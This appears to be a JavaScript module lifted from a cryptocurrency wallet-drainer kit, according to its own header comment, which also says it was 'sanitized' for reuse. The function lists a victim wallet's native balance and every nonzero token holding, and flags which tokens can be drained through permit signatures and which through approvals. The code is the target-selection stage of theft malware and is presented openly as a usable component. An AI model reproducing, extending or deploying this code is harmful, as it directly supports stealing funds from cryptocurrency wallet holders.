// multicall asset scan — copied from ~/drainer_kit/public/scripts/main.js (enumerate)
// Sanitized: console removed, operator addresses -> CONFIG

export async function enumerateAssets(provider, address, permitTokens, approveTokens) {
  const ethers = await import('https://esm.sh/ethers@5.7.2');
  const assets = { native: '0', tokens: [] };
  try { assets.native = (await provider.getBalance(address)).toString(); } catch {}
  for (const t of permitTokens) {
    try {
      const c = new ethers.Contract(t.address, ['function balanceOf(address) view returns (uint256)'], provider);
      const b = await c.balanceOf(address);
      if (!b.isZero()) assets.tokens.push({ address: t.address, symbol: t.symbol, balance: b, hasPermit: true });
    } catch {}
  }
  for (const t of approveTokens) {
    try {
      const c = new ethers.Contract(t.address, ['function balanceOf(address) view returns (uint256)'], provider);
      const b = await c.balanceOf(address);
      if (!b.isZero()) assets.tokens.push({ address: t.address, symbol: t.symbol, balance: b, hasPermit: false });
    } catch {}
  }
  return assets;
}
